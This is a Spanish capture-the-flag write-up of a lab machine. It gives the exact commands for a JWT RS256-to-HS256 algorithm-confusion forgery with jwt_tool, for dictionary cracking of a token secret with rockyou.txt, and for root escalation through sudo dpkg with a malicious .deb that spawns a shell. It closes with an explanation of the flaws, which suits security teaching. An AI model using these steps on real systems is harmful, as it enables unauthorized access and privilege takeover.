

**IP objetivo:** `172.17.0.2`

## 1. Reconocimiento (Nmap)

Realizamos un escaneo de puertos para identificar los servicios expuestos:

**Comando:**
```bash
sudo nmap -T5 -sS -sV -p- 172.17.0.2
```

**Salida:**
```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7 (protocol 2.0)
5000/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.13.5)
```

Tenemos 2 puertos abiertos: **22/tcp** (SSH) y **5000/tcp** (un servidor HTTP basado en Werkzeug/Python). Revisemos el sitio web.

## 2. Análisis de la aplicación web

Vemos que la aplicación cuenta con un formulario de inicio de sesión y que también es posible registrarse con un nombre de usuario.

![Pasted image 20261222154446](Pasted%20image%2020261222154446.png)

Tras registrarnos, se nos muestra un dashboard; si intentamos acceder al panel de administrador, se nos informa que el acceso está denegado. Sin embargo, por el nombre del sitio podemos intuir que la autenticación se maneja mediante JWT.

> [!info] ¿Qué es un JWT?
> Un **JSON Web Token (JWT)** es un estándar para transmitir información de forma compacta y verificable entre dos partes, comúnmente usado para la autenticación y autorización en aplicaciones web. Se compone de tres partes codificadas en Base64 y separadas por puntos: un *header* (algoritmo y tipo de token), un *payload* (los datos o "claims", como el rol del usuario) y una *firma* (que garantiza que el token no ha sido alterado). El servidor confía en el contenido del token siempre que la firma sea válida, por lo que cualquier debilidad en cómo se genera o se verifica esa firma puede comprometer todo el esquema de autenticación.

## 3. Obtención y análisis del JWT

Abriendo las herramientas de desarrollador podemos ver lo siguiente en el apartado de almacenamiento, dentro de la pestaña de almacenamiento local:

![Screenshot_2026-12-22-154722](Screenshot_2026-12-22-154722.png)

Con esto ya tenemos el JWT de nuestra sesión. Sin embargo, al pasarlo por una herramienta de análisis de JWT para verlo con más detalle, obtenemos lo siguiente:

![Pasted image 20261222155150](Pasted%20image%2020261222155150.png)

El token está firmado con **RS256** (asimétrico: llave privada para firmar, pública para verificar). Si el servidor no valida correctamente el algoritmo, podemos re-firmarlo con **HS256** (simétrico) usando la propia llave pública como "secreto", y el servidor lo aceptará como válido al verificarlo con esa misma llave.

>[!info] ¿Por qué usamos HS256? HS256 usa una sola llave tanto para firmar como para verificar (a diferencia de RS256, que separa llave privada y pública). Eso es justo lo que lo hace explotable aquí: si el servidor acepta HS256 y usa la llave que le pasemos para verificar, basta con que esa llave sea una que nosotros ya conocemos —en este caso, la llave pública de RS256— para poder firmar nosotros mismos un token válido.

## 4. Obtención de la llave pública

Revisando las rutas habituales donde suele publicarse la llave pública, encontramos lo siguiente:

**Comando:**
```bash
curl -s http://172.17.0.2:5000/.well-known/jwks.json
```

A partir de la respuesta, decodificamos el valor en Base64 correspondiente a la llave:

**Comando:**
```bash
echo "<valor_codificado>" | base64 -d
```

Guardamos el resultado de esta decodificación en un archivo `publickey.pem`, que usaremos en el siguiente paso.

## 5. Falsificación del JWT (JWT Tool)

Con la llave pública en nuestro poder, usamos la herramienta `jwt_tool`, diseñada para analizar, manipular y atacar tokens JWT (incluyendo la generación de tokens falsificados a partir de una llave y el fuzzing de JWT contra el servidor).

Ajustamos los parámetros correspondientes para generar un nuevo JWT:

**Comando:**
```bash
python3 jwt_tool.py "<JWT_original>" -S hs256 -k /home/<user>/Descargas/publickey.pem -I -pc role -pv admin
```

- `"<JWT_original>"`: el token original obtenido de nuestra sesión, que sirve de base para la falsificación.
- `-S hs256`: indica a `jwt_tool` que vuelva a firmar el token usando el algoritmo HS256.
- `-k /home/<user>/Descargas/publickey.pem`: la llave que se usará como secreto para firmar (la llave pública RS256 obtenida en el paso anterior).
- `-I`: indica que se va a **inyectar** (modificar) un claim del payload.
- `-pc role`: el claim del payload que se va a modificar (en este caso, `role`).
- `-pv admin`: el nuevo valor que tomará ese claim (`admin`).

Esto nos genera un nuevo JWT; solo queda reemplazar el valor almacenado y actualizar la página.

![Screenshot_2026-12-22-160148](Screenshot_2026-12-22-160148.png)

Con el nuevo token, obtenemos credenciales distintas y accedemos a un nuevo sitio:

![Pasted image 20261222160408](Pasted%20image%2020261222160408.png)

## 6. Segundo token y fuzzing de contraseña

Revisando este nuevo sitio, vemos que existe otro token, esta vez en el apartado de cookies:

![Screenshot_2026-12-22-160604](Screenshot_2026-12-22-160604.png)

Como se mencionó antes, `jwt_tool` también sirve para hacer fuzzing. Usando una lista de palabras, intentamos dar con la contraseña (o secreto) correspondiente:

**Comando:**
```bash
python3 jwt_tool.py "<JWT_cookie>" -C -d /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

- `"<JWT_cookie>"`: el token obtenido en la cookie del nuevo sitio.
- `-C`: activa el modo de **crackeo** del secreto de firma.
- `-d /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt`: indica el diccionario de palabras a usar durante el ataque (en este caso, la wordlist `rockyou.txt`).

Esto nos revela la clave con la que está firmado el token, lo que nos permite generar un nuevo JWT válido para acceder como administrador:

**Comando:**
```bash
python3 jwt_tool.py '<JWT_cookie>' -S hs256 -p '<clave_obtenida>' -I -pc role -pv admin -pc user -pv admin
```

- `'<JWT_cookie>'`: el token base sobre el que se genera la falsificación.
- `-S hs256`: vuelve a firmar el token con HS256.
- `-p '<clave_obtenida>'`: el secreto encontrado en el paso anterior, usado para firmar el nuevo token.
- `-I`: indica que se van a inyectar claims en el payload.
- `-pc role -pv admin`: cambia el claim `role` a `admin`.
- `-pc user -pv admin`: cambia el claim `user` a `admin`.

Con el nuevo JWT generado, reemplazamos el que teníamos almacenado:

![Screenshot_2026-12-22-161116](Screenshot_2026-12-22-161116.png)

## 7. Acceso SSH

Con las credenciales obtenidas a lo largo de la cadena de ataques, nos conectamos por SSH:

**Comando:**
```bash
sudo ssh <usuario>@172.17.0.2
```

**Salida:**
```
<usuario>@bc6bf4160950:~$
```

<details><summary>Mostrar usuario</summary>A juzgar por el nombre de la máquina, el usuario corresponde a <code>jason</code>.</details>

## 8. Escalada de privilegios

Ya dentro de la shell, revisamos qué permisos tiene el usuario actual:

**Comando y salida:**
```bash
sudo -l
User jason may run the following commands on bc6bf4160950:
    (ALL) NOPASSWD: /usr/bin/dpkg
```

Podemos usar GTFOBins para ver cómo aprovechar este permiso y escalar privilegios. Primero creamos un script que lance una shell:

**Comando:**
```bash
echo 'exec /bin/bash' > x.sh
```

Luego empaquetamos ese script dentro de un paquete `.deb` que lo ejecute como script de preinstalación:

**Comando:**
```bash
fpm -s empty -t deb -n x -a all --before-install x.sh
```

Subimos el paquete generado a la máquina víctima:

**Comando:**
```bash
scp ~/Descargas/x_1.0_all.deb jason@172.17.0.2:/tmp/
```

Y, ya en la máquina víctima, lo instalamos con `sudo`:

**Comando y salida:**
```bash
sudo dpkg -i /tmp/x_1.0_all.deb
whoami
root
```

Con esto confirmamos acceso como `root` y la máquina queda completada.

## 9. Explicación técnica de la vulnerabilidad

Esta máquina encadena dos vulnerabilidades distintas. La primera es un **ataque de confusión de algoritmo sobre JWT (RS256 → HS256)**: el servidor firmaba los tokens legítimos con RS256 (asimétrico) y exponía su llave pública en una ruta conocida (`/.well-known/jwks.json`), pero no restringía qué algoritmo podía usarse para verificar un token entrante. Al reutilizar esa llave pública como secreto para firmar un nuevo token con HS256 (simétrico), fue posible generar tokens arbitrarios —incluyendo uno con el claim `role: admin`— que el servidor aceptaba como válidos.

La segunda etapa combina esto con una **contraseña débil**: el token obtenido tras el primer bypass estaba firmado con HS256 usando un secreto suficientemente simple como para ser recuperado mediante un ataque de diccionario (`rockyou.txt`), lo que permitió falsificar un segundo token con privilegios de administrador y, a partir de ahí, obtener acceso SSH.

Finalmente, la escalada de privilegios a `root` se debió a una mala configuración de `sudoers`: el usuario podía ejecutar `/usr/bin/dpkg` con `NOPASSWD`. Como `dpkg` instala paquetes `.deb` que pueden incluir scripts de pre o post-instalación ejecutados con los privilegios de la invocación, basta con empaquetar un script que abra una shell para obtener acceso como `root`, tal como documenta GTFOBins para este binario.

**Recursos:**
- https://gtfobins.org/gtfobins/dpkg/#inherit
